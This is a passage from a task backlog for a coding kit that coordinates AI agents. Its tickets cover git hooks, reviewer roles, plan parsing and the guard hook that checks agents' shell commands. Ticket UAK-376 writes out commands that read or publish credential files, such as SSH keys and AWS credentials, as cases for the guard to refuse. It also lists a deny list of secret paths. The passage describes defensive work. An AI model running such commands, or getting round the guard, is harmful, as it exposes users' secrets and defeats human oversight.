- **Acceptance:** what was seen (notes of 2026-12-11, v6.13, Claude Code and Cursor: "merge gate smoke fails with next dev ENOENT .next/dev/server/pages/_app/build-manifest.json in the temp candidate; diff only touches pure game logic" and "/ returns 500 (missing .next/dev build-manifest), so every approved task goes to the human queue"; read on main 0349420): the adapter `init-smoke` writes for Next.js boots `npm run dev -- --port $PORT --hostname 127.0.0.1` (`smoke_detect`), whose first request compiles the page, and `smoke_boot` ends its wait at the first 5xx: `[5][0-9][0-9]) break;;`, then BOOT_FAIL, after: a 5xx is final only when the app has answered 5xx on every probe for at least 10 s, or at the timeout; a 5xx followed by an answer below 500 inside that window is BOOT_PASS, and the line says so ("answered 500 first, then 200 after N s"). An app that keeps answering 5xx fails as today, with its output, at most 10 s later than today and never after the timeout; an app that exits, and an app that never answers, fail as today, the test boots a stand-in server (Python's http.server, started by `smoke_boot` itself as any adapter is) that answers 500 to its first three requests and 200 after: BOOT_PASS; one that always answers 500: BOOT_FAIL within 15 s; one that answers 404: BOOT_PASS at once, as today
- **Tests:** a_first_5xx_then_200_passes, a_5xx_that_stays_fails_within_the_window, a_4xx_still_passes_at_once
- **Verify:** `python3 kit/.uak/tests/test_smoke_boot_dev_5xx.py && python3 kit/.uak/tests/test_smoke_onboarding.py`
- **Next step:** the `case "$code" in [1-4][0-9][0-9]) rc=0; break;; [5][0-9][0-9]) break;; esac` line of `smoke_boot`

## UAK-352 · The black box and the token publish sign their claims commits with the checkout's git identity

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/bb#publish, kit/.uak/bin/tokens#publish_rows, kit/.uak/tests/test_claims_signer_identity.py, kit/.uak/tests/timings/test_claims_signer_identity.txt
- **Reads:** kit/.uak/bin/lib/tx.sh#remote_setup,#fresh_state, kit/.uak/tests/test_tokens_publish_reach.py, kit/.uak/tests/test_bb_flush_no_hooks.py
- **Test-First:** yes
- **Acceptance:** what was seen (note of 2026-12-15, v6.13, Devin: "bb flush and tokens --publish sign their commits on claims with the agent's name and uak@localhost; in a project that requires commits only in the human's name, GIT_AUTHOR_* and GIT_COMMITTER_* must be exported", translated from Spanish; read on main 0349420): `publish` in kit/.uak/bin/bb and `publish_rows` in kit/.uak/bin/tokens both run `config user.name "${UAK_AGENT:-uak}"` and `config user.email uak@localhost` on their temp clone, while every claims transaction (`remote_setup` in lib/tx.sh) takes `git config user.name` and `user.email` of the checkout and falls back to the agent and uak@localhost only when they are empty, after: both read the checkout's user.name and user.email the way `remote_setup` does, with the same fallback; GIT_AUTHOR_* and GIT_COMMITTER_* in the environment still win, as git makes them, the test sets user.name and user.email in a throwaway project with a local bare remote: the claims commits of `bb flush` and `tokens --publish` name that person; with neither set (an empty global config for the run), they name the agent and uak@localhost, as today; test_tokens_publish_reach.py passes unchanged
- **Tests:** bb_flush_signs_as_the_checkout, tokens_publish_signs_as_the_checkout, no_identity_falls_back_to_the_agent
- **Verify:** `python3 kit/.uak/tests/test_claims_signer_identity.py && python3 kit/.uak/tests/test_tokens_publish_reach.py`
- **Next step:** the `git -C "$tmp" config user.name "${UAK_AGENT:-uak}"` line of `publish` in kit/.uak/bin/bb, then the same line of `publish_rows`

## UAK-353 · A Cursor project is told how to stop Cursor's co-author line before the guard refuses every commit

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/doctor#new:block:cursor-attribution, kit/.cursor/rules/uak.mdc, kit/.uak/docs/WHY.md#new:row:cursor-attribution, kit/.uak/tests/test_cursor_attribution.py, kit/.uak/tests/timings/test_cursor_attribution.txt
- **Reads:** kit/.uak/bin/lib/trailers.sh, kit/.uak/bin/guard#check_bash, install.sh
- **Test-First:** yes
- **Acceptance:** what was seen (3 guard refusals from Cursor sessions on v6.13, "this command would write a line that names an AI tool as a co-author or as the source of the work into a commit message or a pull request", and two notes of 2026-12-11: "Cursor harness appends a Co-authored-by trailer to every git commit an agent runs, so guard refuses every commit from a Cursor agent"; read on main 0349420): `grep -n attribution kit/.uak/bin/doctor` finds only Claude Code's settings check (the `"attribution"` lines of the settings block); kit/.cursor/rules/uak.mdc, the rule Cursor always applies, has 14 lines and none about it; install.sh says it only for Claude Code's settings, after: the author reads Cursor's own documentation for the setting that adds the line and quotes its name, the page and the date read in the new WHY.md row; if the documentation names no setting, the row says so and the lines below say "Cursor's commit attribution setting" without inventing a name, doctor, in a project with `.cursor/`, prints one W line: Cursor adds a co-author line to an agent's commits unless that setting is off, the kit refuses those commits, and the human turns it off in Cursor; in a project without `.cursor/` it prints nothing new, the Cursor rule gains one line: a refusal for a co-author line the agent did not write comes from that setting; tell the human by a message, never work around the refusal. The rule stays at most 16 lines, the guard's refusal and the commit-msg hook are unchanged (this task holds no region of the guard)
- **Tests:** doctor_names_the_cursor_setting, no_cursor_folder_no_line, the_cursor_rule_says_what_to_do
- **Verify:** `python3 kit/.uak/tests/test_cursor_attribution.py`
- **Next step:** the settings block of kit/.uak/bin/doctor that ends with the attribution warning (`has no attribution setting`): the new block goes after it

## UAK-354 · The reviewer role can be taken back, and every refusal about it names the human's command

- **Type:** feature
- **Priority:** P1
- **Estimate:** 5 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/review-merge.sh#register_reviewer_mutate,#review_mutate,#new:unregister_reviewer_mutate, kit/.uak/bin/uak#new:block:unregister-reviewer-args, kit/.uak/bin/lib/commands.tsv#new:block:cmd-unregister-reviewer, kit/.uak/docs/CLI.md#row:register-reviewer,#new:row:unregister-reviewer, kit/.uak/bin/lib/status.sh#next_for_role, kit/.uak/tests/test_reviewer_role_back.py, kit/.uak/tests/timings/test_reviewer_role_back.txt
- **Reads:** kit/.uak/bin/lib/review-merge.sh#registered_reviewer,#review_identity_eligible, kit/.uak/bin/lib/claim.sh#retire_mutate, kit/.uak/tests/test_next_reviewer.py, kit/.uak/tests/test_reviewer_next.py
- **Test-First:** yes
- **Acceptance:** what was seen (note of 2026-12-04, v6.13: "Setup registered every agent as reviewer; registered reviewers get no implementation work, so with 14 AVAILABLE tasks no agent can claim one, and there is no unregister command"; note of 2026-12-15, v6.13: "review --start refused for a fresh reviewer identity … brief --for review could say up front that the reviewer must be registered and print the command for the human"; 11 refusals "The reviewer needs an active own claim or a registered role." in the harvest, v5.3 to v6.13; read on main 0349420): `grep -n unregister kit/.uak/bin/lib/commands.tsv` finds nothing; `register_reviewer_mutate` only writes roles/reviewers/NAME.md; `next_for_role` tells a registered reviewer "it is offered reviews, never implementation work"; `review_mutate` refuses with that one sentence and no command, after: `UAK_HUMAN=NAME UAK_AGENT= bash .uak/bin/uak unregister-reviewer NAME...` (from the main checkout, a human only, the same rules as register-reviewer) removes roles/reviewers/NAME.md for each name; an identity without the role is offered implementation work by `next` again; an identity with no role is "OK, had no role", not an error, register-reviewer, when after it every identity seen on claims (meta/agents) and not retired holds the role, adds one line: nobody is offered implementation work now, and the human's unregister line, `next` for a registered reviewer with nothing to review while the backlog has AVAILABLE tasks names the human's unregister line for that identity (inside next's 15-line budget), the refusal of `review` names both ways: claim a task with `bash .uak/bin/wt new ID`, or a human registers this identity: the exact register-reviewer line with its name. The first words of the refusal and its UAK_CODE stay as they are, this task touches the gate's library: the merge goes to the human
- **Tests:** unregister_takes_the_role_back, only_a_human_unregisters, registering_everyone_is_said, next_names_the_way_back, the_review_refusal_names_both_ways
- **Verify:** `python3 kit/.uak/tests/test_reviewer_role_back.py && python3 kit/.uak/tests/test_next_reviewer.py && python3 kit/.uak/tests/test_reviewer_next.py`
- **Next step:** `register_reviewer_mutate` in lib/review-merge.sh (the new mutation removes what it writes); the `land-args` block of kit/.uak/bin/uak shows how a new command's arguments are added

## UAK-355 · The guard's subagent cap reads the subagent's own model, never the parent session's

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/guard#check_agent,#new:tool_input_field, kit/.uak/tests/test_guard_agent_model_key.py, kit/.uak/tests/timings/test_guard_agent_model_key.txt
- **Reads:** kit/.uak/bin/guard#json_field,#tier_of,#model_of_agent,#tier_class, kit/.uak/tests/test_v3.py
- **Test-First:** yes
- **Acceptance:** what was seen (note of 2026-12-12, v6.13: "guard agent counts a model:sonnet subagent (design-critic) as strong when the parent session runs Opus: json_field model reads the first "model" key of the hook input"; and one refusal "Opus subagent budget … is spent" on v6.13; played again on 2026-12-15 on main 0349420 in a throwaway Git folder with `.claude/agents/design-critic.md` saying `model: sonnet` and `Opus-Subagents-Per-Session: 1`, a payload with a top-level `"model":"claude-opus-5-5"` before `"tool_input":{"subagent_type":"design-critic"}`, as the note describes it, given twice to `guard agent`): the first passed, the second printed "UAK_GUARD: blocked · Opus subagent budget (strong tier: Opus, Astra, GPT-5.6 Sol) for this session is spent (1/1)" with exit 2, and .git/uak-agents.log said `strong design-critic`. `check_agent` reads `json_field model` of the whole payload, after: the model of a PreToolUse payload is read only inside `tool_input`, whatever the order of the keys; with no model there, the agent's definition (`model_of_agent`) decides, as today; a top-level model is never the subagent's. Payloads without `tool_name` (Codex and Cursor SubagentStart) read no model, as today, the same two calls: both pass, the log says `balanced design-critic`; a `tool_input` with `"model":"opus"` is still strong and still capped; test_v3.py passes unchanged
- **Tests:** a_parent_model_is_not_the_subagents, a_tool_input_model_still_counts, key_order_does_not_matter
- **Verify:** `python3 kit/.uak/tests/test_guard_agent_model_key.py && python3 kit/.uak/tests/test_v3.py`
- **Next step:** the `model=$(printf '%s' "$input" | json_field model)` line of `check_agent`

## UAK-356 · IDEA.md can be committed on main after the plan has tasks, like the other planning files

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** -
- **Paths:** kit/.githooks/pre-commit, kit/.uak/tests/test_precommit_idea.py, kit/.uak/tests/timings/test_precommit_idea.txt
- **Reads:** kit/.uak/tests/test_direct_main.py, kit/.uak/modes/sprint.md
- **Test-First:** yes
- **Acceptance:** what was seen (note of 2026-12-12, v6.13: "after the plan has tasks, the pre-commit hook refuses a commit of IDEA.md on main, so a reviewer's fixes to the idea cannot reach main without a human override"; played again on 2026-12-15 on main 0349420: a throwaway repo on main with a task in .uak/TASKS.md, IDEA.md staged, kit/.githooks/pre-commit run): "main takes work through tasks: bash .uak/bin/wt new ID (or a human: UAK_DIRECT_MAIN=1 git commit … for a hotfix)", exit 1. The hook's list lets through .uak/, the harness folders, AGENTS.md, CLAUDE.md, GEMINI.md, .mcp.json, .gitignore and .gitattributes, not IDEA.md, after: a commit on main of IDEA.md alone (or with the files already allowed) passes; a commit that adds any other file is refused as today; the sprint rule that a rename after T-50% needs a human `uak decision` is unchanged (it is a rule of the mode, not of the hook), test_direct_main.py passes unchanged
- **Tests:** idea_md_commits_on_main, other_files_are_still_refused
- **Verify:** `python3 kit/.uak/tests/test_precommit_idea.py && python3 kit/.uak/tests/test_direct_main.py`
- **Next step:** the `/^(AGENTS\.md|CLAUDE\.md|GEMINI\.md|\.mcp\.json|\.gitignore|\.gitattributes)$/` line of kit/.githooks/pre-commit

## UAK-357 · `plan --check` reads an Estimate on its own line, whatever field comes after it

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/plan.sh#plan_waits_notice, kit/.uak/tests/test_plan_estimate_line.py, kit/.uak/tests/timings/test_plan_estimate_line.txt
- **Reads:** kit/.uak/bin/lib/plan.sh#plan_check_run, kit/.uak/tests/test_plan_check.py
- **Test-First:** yes
- **Acceptance:** what was seen (note of 2026-12-11, v6.13: "plan --check reads Estimate with the next line appended (no hours computed)"; read on main 0349420 on 2026-12-15): the Python of `plan_waits_notice` keeps a field open until the next field named in `KEYS` (Priority, Paths, Reads, Depends on, Verify, Next step, Estimate, Acceptance, Tests, Type) and appends every other line to it, so an Estimate followed by `- **Test-First:** yes` (or Freeze-Allowed, Recipe) becomes "4 h\n- test-first: yes"; `hours()` matches it with `^~?\s*([0-9]+(?:[.,][0-9]+)?)\s*(.*)$`, and `python3 -I -c` of that pattern on "4 h\n- test-first: yes" printed `None` (on "4 h" it matches): the task is counted as having no hours, after: the Estimate is read from its own line only (the text after "Estimate:" up to the end of that line); a plan whose tasks put Test-First, Freeze-Allowed or any other field after Estimate gets the same hours and chain as one that puts Depends on there; an Estimate that is not hours is still named as today, test_plan_check.py passes unchanged
- **Tests:** estimate_followed_by_another_field_is_read, estimate_that_is_not_hours_is_still_named
- **Verify:** `python3 kit/.uak/tests/test_plan_estimate_line.py && python3 kit/.uak/tests/test_plan_check.py`
- **Next step:** `parse()` in the Python of `plan_waits_notice`: the `elif key:` branch that appends the next line

## UAK-358 · `integrate` does not record work as unreviewed for commits that came with a merge of the base after the approval

- **Type:** bug
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** UAK-419 (the three tasks change lines of `integrate_mutate`, which has no smaller region: they go shortest first)
- **Paths:** kit/.uak/bin/lib/done.sh#integrate_mutate,#integrate_name_unreviewed, kit/.uak/tests/test_integrate_base_merges.py, kit/.uak/tests/timings/test_integrate_base_merges.txt
- **Reads:** kit/.uak/bin/lib/review-merge.sh#rm_main_merges_only,#approval_check, kit/.uak/bin/lib/done.sh#integrate_approved_ancestor,#integrate_unreviewed_record, kit/.uak/tests/test_integrate_unreviewed.py, kit/.uak/tests/test_integrate_on_main.py
- **Test-First:** yes
- **Acceptance:** what was seen (note of 2026-12-04, v6.13: "integrate marked Unreviewed: yes for commits of another task, already approved, that came with the merge of main", translated from Spanish; read on main 0349420 on 2026-12-15): AGENTS.md §4.7 says "Merging main after an approval needs no new review", and `approval_check` accepts an approved SHA followed only by merges of the base (`rm_main_merges_only`); but the outside path of `integrate_mutate` sets `unreviewed=no` only when the approved SHA is the tip (`[ "$rsha" = "$tip" ]`), and `integrate_name_unreviewed` lists every non-merge commit between the approved SHA and the tip that is on the base, the base's own commits included, after: on that path, an approval whose SHA is followed only by merges of the base counts as the tip's (the same `rm_main_merges_only` rule): no `Unreviewed: yes`, no review offered after the merge, and the commits named as unreviewed are only those of the task's branch that are not on the base before its merge; a commit of the task after the approval is still named and still makes the work unreviewed, test_integrate_unreviewed.py and test_integrate_on_main.py pass unchanged
- **Tests:** a_base_merge_after_the_approval_is_not_unreviewed, the_bases_commits_are_not_named, a_task_commit_after_the_approval_still_is
- **Verify:** `python3 kit/.uak/tests/test_integrate_base_merges.py && python3 kit/.uak/tests/test_integrate_unreviewed.py && python3 kit/.uak/tests/test_integrate_on_main.py`
- **Next step:** the `if [ "$approval" != none ] && [ -n "$rsha" ] && [ "$rsha" = "$tip" ]` line of `integrate_mutate`

## UAK-359 · A task with no Tests says at claim that done will ask for a red, and the way out

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/done.sh#test_brief, kit/.uak/tests/test_claim_brief_no_tests.py, kit/.uak/tests/timings/test_claim_brief_no_tests.txt
- **Reads:** kit/.uak/bin/lib/done.sh#test_gate, kit/.uak/tests/test_v510.py
- **Test-First:** yes
- **Acceptance:** what was seen (note of 2026-12-13, v6.13: "done asks for a recorded red although the task has no Tests; it was known only at the end", translated from Spanish; 5 refusals "No red recorded for ID" on v6.13; read on main 0349420 on 2026-12-15): `test_brief`, the claim's line, says to write the tests, then the stub, then to run the red step, whether or not the task names tests, and never `--no-red`; `test_gate` at done is the first place that names `done ID ... --no-red "why"`, after: at claim, a task whose Tests is empty, `-` or none, where done will require a red (Type bug, or Test-First yes or required in PROJECT.md), gets one line instead: it names no tests and done needs a red: write one test that fails on its assertion and run `uak red ID` (read); nothing a test can show first: `done ID ... --no-red "why"`. Where done only warns, the line says it warns. A task with Tests keeps today's line; `next` keeps its 15-line budget, test_v510.py passes unchanged
- **Tests:** no_tests_and_a_required_red_is_said_at_claim, a_warning_policy_says_it_warns, tasks_with_tests_keep_the_line
- **Verify:** `python3 kit/.uak/tests/test_claim_brief_no_tests.py && python3 kit/.uak/tests/test_v510.py`
- **Next step:** the `names=$(rm_task_value Tests)` line of `test_brief`

## UAK-360 · `uak red` and `smoke --affected` run a task's amended Verify, not the one in TASKS.md

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/red, kit/.uak/bin/smoke#new:block:affected-verify, kit/.uak/tests/test_red_amended_verify.py, kit/.uak/tests/timings/test_red_amended_verify.txt
- **Reads:** kit/.uak/bin/lib/backlog.sh#backlog_canonical, kit/.uak/bin/lib/plan.sh#plan_amend_mutate, kit/.uak/tests/test_claims_read.py
- **Test-First:** yes
- **Acceptance:** what was seen (note of 2026-11-21, v6.7: "uak red reads Verify from TASKS.md before the amended Verify on claims, so an amended task runs the old command"; read on main 0349420 on 2026-12-15): kit/.uak/bin/red reads Verify from .uak/TASKS.md first and runs `uak status --task ID` only when TASKS.md has none; the `--affected` block of kit/.uak/bin/smoke does the same. `plan --amend` writes the new Verify to claims (backlog/AMEND.md), which only `backlog_canonical`, and so `status`, applies, after: both run `uak status --task ID` first; only when that read fails (no remote, no network) they read .uak/TASKS.md, and then say once: "Verify read from .uak/TASKS.md: claims could not be read, so an amended Verify is not seen", the test amends a task's Verify on a local bare remote: running `uak red ID` gives the amended command; `smoke --affected` prints `Verify (ID):` with the amended one; with the remote unreachable both run TASKS.md's and print the line
- **Tests:** red_runs_the_amended_verify, smoke_affected_runs_the_amended_verify, offline_falls_back_and_says_so
- **Verify:** `python3 kit/.uak/tests/test_red_amended_verify.py`
- **Next step:** the `if [ -z "$cmd" ] && [ -f .uak/TASKS.md ]` block of kit/.uak/bin/red; in kit/.uak/bin/smoke the lines of `--affected` that read the task's Verify (`for tf in "$top/.uak/TASKS.md"` to the `uak status --task` line) go into the new block `affected-verify`

## UAK-361 · `wt repair` puts the worktrees and their claims back after the project folder moved

- **Type:** feature
- **Priority:** P2
- **Estimate:** 3 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/wt#usage,#new:block:repair,#new:wt_repair, kit/.uak/tests/test_wt_repair.py, kit/.uak/tests/timings/test_wt_repair.txt
- **Reads:** kit/.uak/bin/wt#wt_path,#write_env, kit/.uak/bin/lib/claim.sh#claim_mutate, kit/.uak/tests/test_wt_resume_claim.py
- **Test-First:** yes
- **Acceptance:** what was seen (note of 2026-11-21, v6.6: "after moving repo folder, claim still shows old Worktree path; no command to relocate it"; read on main 0349420 on 2026-12-15): `grep -n "relocate\|repair" kit/.uak/bin/wt` finds nothing; a claim's Worktree is written at claim, at a resume (`claim_mutate` with `UAK_WT_RESUME=1`, which `wt new` passes for a claim the identity already owns) and at done; `red` and `resolve_task_tip` read it, after: `bash .uak/bin/wt repair`, run in the moved main checkout, runs `git worktree repair` for the worktrees found in the folder `wt_path` gives now (`<main>-wt/`), then, for each task worktree whose `.uak-env` identity owns its task's claim, records the new path through the resume path (`UAK_WT_RESUME=1`, no new claim, no lease rule changed). One line per worktree: repaired and claim updated, repaired (claim not this identity's), or not found. Nothing is deleted, the test makes a project with two task worktrees on a local bare remote, moves the main folder and its `-wt` folder, runs `wt repair`: `git worktree list` names the new paths and after it `uak status --task ID` prints the new Worktree; `wt help` lists `repair`
- **Tests:** repair_fixes_the_git_links, repair_updates_the_owned_claims, another_identitys_claim_is_left
- **Verify:** `python3 kit/.uak/tests/test_wt_repair.py && python3 kit/.uak/tests/test_wt_resume_claim.py`
- **Next step:** the `(cd "$path" && UAK_WT_RESUME=…` line of `wt new` shows the call the repair makes for each owned worktree

## UAK-362 · `design shoot` uses the project's Node Playwright when Python's is not installed

- **Type:** feature
- **Priority:** P2
- **Estimate:** 5 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/design_round.py#find_capture,#cmd_shoot, kit/.uak/bin/lib/design_shoot_node.js, kit/.uak/tests/test_design_shoot_node.py, kit/.uak/tests/timings/test_design_shoot_node.txt
- **Reads:** kit/.uak/bin/lib/design_round.py#capture_one,#read_qa, kit/.uak/tests/test_design_shoot_qa.py, kit/.uak/tests/test_design_shoot_full.py
- **Test-First:** yes
- **Acceptance:** what was seen (note of 2026-12-04, v6.13: "design shoot needs Python Playwright or a system Chrome; in a Next.js stack with Node Playwright installed it captured nothing, so variants were shot with a Node script"; read on main 0349420 on 2026-12-15): `find_capture` tries UAK_DESIGN_SHOOT, `uak-design-shoot` on PATH, Python's `playwright`, MotionSites' shoot.py, then "no capture tool"; nothing looks at the project's node_modules, and the refusal names only `pip install playwright`, after: when Python's Playwright is absent, node is on PATH and the project root resolves `playwright`, `@playwright/test` or `playwright-core` (Node's own resolution from the root), `find_capture` returns `node` with a new script of the kit, `design_shoot_node.js`, that writes what the Python capture writes for a variant: 1920, 1280 and 390 PNGs, the `-full` ones, qa.json from the same QA, MEDIA and MASS scripts (handed to it in a JSON file, not copied), and the same SHOOT_TIMEOUT lines; `how` names it ("playwright (node, from the project)"). Python's Playwright, when present, stays first; the refusal names both installs, the test puts a stand-in `playwright` package in a throwaway project's node_modules (its chromium writes a small valid PNG for each screenshot and answers the QA script with a fixed object) and no Python Playwright: `design shoot R1` writes the files and qa.json; with no node on PATH the case prints `SKIP name (no node)`, never PASS; test_design_shoot_qa.py passes unchanged
- **Tests:** node_playwright_is_found_from_the_project, the_node_capture_writes_what_python_writes, python_playwright_stays_first
- **Verify:** `python3 kit/.uak/tests/test_design_shoot_node.py && python3 kit/.uak/tests/test_design_shoot_qa.py`
- **Next step:** the `import playwright` try of `find_capture`: the Node check goes after it, before the MotionSites fallback

## UAK-363 · `whoami`, `roles` and `events` answer with the command that does it

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/hints.sh#unknown_hint, kit/.uak/tests/test_hints_whoami.py, kit/.uak/tests/timings/test_hints_whoami.txt
- **Reads:** kit/.uak/tests/test_unknown_command_hints.py, kit/.uak/tests/test_cli_spelling_hints.py, kit/.uak/bin/lib/commands.tsv
- **Test-First:** yes
- **Acceptance:** what was seen (harvest of 2026-12-15, v6.13: `uak whoami` 3 times, `uak roles` and `uak events` once each; run on main 0349420 on 2026-12-15 in the kit's checkout): each printed only "ERROR: Unknown command: whoami (uak help lists them)." (the same for roles and events), while `agents`, `owners` and `cli` already get a sentence in `unknown_hint`, after: `whoami` names where the identity comes from (the shell's UAK_AGENT, else UAK_AGENT in the `.uak-env` of a task worktree; a human's is UAK_HUMAN) and `bash .uak/bin/uak status` (read) for who holds what; `roles` names `register-reviewer` (a human's) and where the roles live on claims (`roles/reviewers/`); `events` names the timeline command with a task ID for one task's story and the dash command for the team (both as `bash .uak/bin/` lines). The first words, the exit code and UAK_CODE stay as they are (messages are an API), test_unknown_command_hints.py passes unchanged
- **Tests:** whoami_names_the_identity_sources, roles_names_register_reviewer, events_names_timeline
- **Verify:** `python3 kit/.uak/tests/test_hints_whoami.py && python3 kit/.uak/tests/test_unknown_command_hints.py`
- **Next step:** the first `case "$CMD" in` of `unknown_hint`, next to the `agents)` line

## Part C: what the reviews of v7.0 left open (follow-ups 1 to 60)

Twenty-nine tasks from the first half of the maintainer's follow-ups of 3 to 10 December (sections A to J, items 1 to
60). Each item was looked up on main at 0349420e1 on 2026-12-15: most of sections A to G were closed by UAK-287 to 332
and are listed at the end; what is still real is here. Security first (the guard, the secret scans, the AI-line check),
then the test that stopped main three times, the Windows and macOS timings, wrong messages, and test gaps.

The guard is one function, `check_bash`, of about 700 lines, and UAK-325 to 327 had to wait for each other because each
held it. So UAK-375 adds one call at its end that runs every function named `guard_rule_*`; the new guard rules (UAK-376
to 378, and UAK-411 of Part D) are each a new function of their own and wait only for UAK-375. The other guard tasks
hold other functions (`check_prompt`, `push_base_msg`). Paths are by region; every function named starts at column 0 on
main. UAK-387 and UAK-402 hold the top-level lines they change as new blocks of kit/.uak/bin/uak and install.sh.
kit/.githooks/pre-commit has no region, so UAK-388 comes after UAK-356 and before UAK-339; UAK-379 comes before UAK-407
(the settings files); UAK-394 is the first of the three tasks in `integrate_mutate`. Two wait for UAK-330, which is
CLAIMED and holds kit/.uak/bin/doctor and kit/.uak/bin/lib/workspace.js: UAK-390 and UAK-395. One touches the merge
gate's library (UAK-399): the merge goes to the human. Four move or edit lines of an existing test (UAK-382, 383, 384,
385): `done` refuses that without a human's allow of the tests (read `uak allow ID --tests`), which each hand-in asks for.

Evidence: guard answers were read through `guard bash claude` with the JSON payload on stdin, in a throwaway Git folder
made with `mktemp -d` (the commands were only shown to the guard, never run). Timings come from the CI job logs of
2026-12-06 and 07 kept on the maintainer's machine (runs 47668768182, 47723260583 and 47799177644; the time from a
file's log group to its end, as scripts/ci_timings.py reads it).

## UAK-375 · The guard runs each rule added after v7.0 as a function of its own

- **Type:** feature
- **Priority:** P0
- **Estimate:** 2 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/guard#check_bash,#new:guard_rules,#new:gr_words,#new:gr_ask, kit/.uak/tests/test_guard_rule_functions.py, kit/.uak/tests/timings/test_guard_rule_functions.txt
- **Reads:** kit/.uak/bin/guard#shell_words,#segments,#block,#ask_human, kit/.uak/tests/test_guard_command_words.py, kit/.uak/tests/test_hack.py
- **Test-First:** yes
- **Acceptance:** what was seen (read on 2026-12-15, main 0349420e1): `check_bash` runs from line 1952 to 2649 of kit/.uak/bin/guard and holds every rule inline; v70-final.md says of UAK-325, 326 and 327 "they form one chain on `check_bash`". This plan adds three rules (UAK-376, 377, 378), after: after its own rules and before its question (the `hw=` lines), `check_bash` calls `guard_rules`, which runs every function whose name starts with `guard_rule_`, in name order, found by `compgen -A function` (a builtin, Bash 3.2 has it). A rule reads `GR_CMD` (the command as the `.env` rules read it: prose of 3 or more words dropped, quotes kept, before their `.env` filter) and `GR_RAW` (the payload's command), and calls `gr_words` for the words of every segment as `shell_words` reads them, at its levels: read on the first call, kept for the next rule, never read when no rule asks. A rule refuses with `block REASON`, or adds a question with `gr_ask TEXT` (joined to the question `check_bash` asks, refused where the harness cannot ask), the test copies the guard into a scratch folder, appends a rule `guard_rule_zz_probe` that refuses one word and asks on another, and reads the answers; with no `guard_rule_*` function the guard answers as main does on every row of the test_guard_*.py files it reads, cost: a command no rule names starts no process more than on main (the test counts processes for `ls`, `git status` and a 300-line heredoc, as test_guard_command_words.py counts); `gr_words` runs `shell_words` at most once per command, what must not change: every case of the test_guard_*.py files
- **Tests:** a_rule_function_is_run_by_check_bash, a_rule_can_refuse_and_ask, words_are_read_once_and_only_when_asked, no_rule_costs_no_process
- **Verify:** `python3 kit/.uak/tests/test_guard_rule_functions.py && python3 kit/.uak/tests/test_guard_command_words.py`
- **Next step:** the line `hw=` after the `.env` loop in `check_bash`: the call of `guard_rules` goes right before it

## UAK-376 · The guard refuses a command that reads or sends a credential file, however its path is written

- **Type:** bug
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** UAK-375
- **Paths:** kit/.uak/bin/guard#new:guard_rule_credential_paths, kit/.uak/docs/WHY.md#new:row:UAK-376, kit/.uak/tests/test_guard_credential_paths.py, kit/.uak/tests/timings/test_guard_credential_paths.txt
- **Reads:** kit/.uak/settings/settings.sprint.json, kit/.uak/settings/settings.marathon.json, kit/.uak/bin/guard#check_bash,#shell_words, kit/.uak/tests/test_settings_research.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-15, main 0349420e1, `guard bash claude` as described in the intro; follow-ups I15, 24 and 25): allowed with no question: `cat ~/.ssh/id_rsa`, `cat $HOME/.aws/credentials`, `cat /home/someone/.git-credentials`, `cat ~/.gnupg/private-keys-v1.d/x.key`, `git commit -F ~/.ssh/id_rsa`, `git commit --template ~/.netrc`, `gh pr create --title x --body-file ~/.aws/credentials`, `gh pr review 3 --comment -F ~/.netrc` and `git commit -F .env`. The settings' `deny` lists (`Read(~/.ssh/**)`, `Read(~/.aws/**)`, …) bind the Read tool, not a shell command, and the guard's `.env` rule knows `cat`, `grep`, `cp` and the like, not `-F`, after: `guard_rule_credential_paths` refuses a command when one of its words (`gr_words`) names a path of the settings' `Read(...)` deny list that is outside the project (`~/.ssh/`, `~/.aws/`, `~/.config/gcloud/`, `~/.config/gh/`, `~/.docker/config.json`, `~/.kube/config`, `~/.npmrc`, `~/.pypirc`, `~/.netrc`, `~/.git-credentials`, `/proc/*/environ`, `~/.claude/.credentials.json`, the shell histories, `~/.cargo/credentials.toml`, `~/.azure/`, `~/.vault-token`, `~/.config/op/`) or `~/.gnupg/`, written with `~`, `$HOME`, `${HOME}`, the value of `$HOME`, `/home/NAME`, `/Users/NAME`, `C:/Users/NAME` or `/c/Users/NAME`; and when `.env` (the names the `.env` rule knows) is the file of `git commit -F`, `--file`, `-t`, `--template`, of `gh pr create|edit|review|comment` and `gh issue create|comment` `-F` or `--body-file`, or of `gh api --input`. The reason names the kind and the way out (read `.env.example`; ask the human which variable exists), what passes: a public key (`*.pub`), `ls ~/.ssh`, `test -f ~/.netrc`, a path that only shares a prefix (`~/.sshd_notes`), a commit message, or a message to another agent, that mentions the path, one list: the test reads the deny lists of both settings files and checks the guard's list holds each `Read(~/…)` entry (UAK-379 adds `~/.gnupg/**` there; the test passes before and after it), both readings of the guard (as Linux reads it and with `UAK_TEST_SHORT=0`); the row `UAK-376` of WHY.md cites follow-ups 15, 24 and 25
- **Tests:** credential_paths_are_refused_in_every_spelling, a_credential_file_cannot_be_published_with_a_file_flag, public_keys_and_listings_pass, mentions_in_prose_pass, the_list_holds_the_settings_deny_list
- **Verify:** `python3 kit/.uak/tests/test_guard_credential_paths.py`
- **Next step:** the `.env` loop at the end of `check_bash` (how it reads segments); the new function sits after `check_bash`

## UAK-377 · The guard refuses a command that prints the whole environment

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-375
